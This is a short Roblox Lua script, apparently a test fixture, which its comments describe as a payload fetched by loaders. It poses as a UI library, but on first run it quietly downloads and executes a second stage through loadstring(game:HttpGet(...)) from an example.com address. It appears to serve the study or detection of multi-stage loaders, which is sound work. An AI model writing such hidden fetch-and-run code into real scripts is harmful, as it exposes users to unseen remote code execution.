-- Payload the s77/s78 loaders fetch (served as the fake HTTP body, obfuscated: tools/obf/README.md).
-- A UI library that chains one more stage the first time it runs.
local Lib = {}
Lib.__index = Lib
function Lib.new(title)
	local self = setmetatable({title = title, tabs = {}}, Lib)
	local gui = Instance.new("ScreenGui")
	gui.Name = title
	gui.Parent = gethui and gethui() or game:GetService("CoreGui")
	self.gui = gui
	print("LD_02 window", title)
	return self
end
function Lib:Tab(name)
	local f = Instance.new("Frame")
	f.Name = name
	f.Parent = self.gui
	table.insert(self.tabs, f)
	print("LD_03 tab", name, #self.tabs)
	return f
end
if not getgenv().LoaderStage2 then
	getgenv().LoaderStage2 = true
	print("LD_01 stage1 payload")
	local inner = loadstring(game:HttpGet("https://example.com/loader-stage2.lua"))
	print("LD_04 stage2 returned", type(inner()))
else
	print("LD_05 stage2 payload")
end
return Lib
